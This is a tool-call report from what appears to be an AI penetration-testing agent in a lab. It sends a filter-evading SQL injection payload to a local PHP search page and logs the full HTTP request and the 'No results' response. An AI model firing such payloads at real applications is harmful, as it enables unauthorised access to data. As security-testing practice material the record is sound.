# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Call ID**: 3EcLUirwZ3qWs9Gu27yvc8sj4vn

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=test'/**/OR/**/'1'='1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (305 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 56
Content-Type: application/x-www-form-urlencoded

username=test%27%2F%2A%2A%2FOR%2F%2A%2A%2F%271%27%3D%271
[info] remote 127.0.0.1:8080 is open
[info] dns: 157ns, connect: 328.731µs, server: 3.566998ms, total: 4.676844ms
[info] response: HTTP/1.1 200 OK (body size: 372)
[info] request packet [size:305] saved to /home/djx/yakit-projects/temp/http-request-3028876859.txt
[info] response packet [size:570] saved to /home/djx/yakit-projects/temp/http-response-390651431.txt
[info] response packet (570 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:48:48 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>
``````````

## STDERR

(empty)
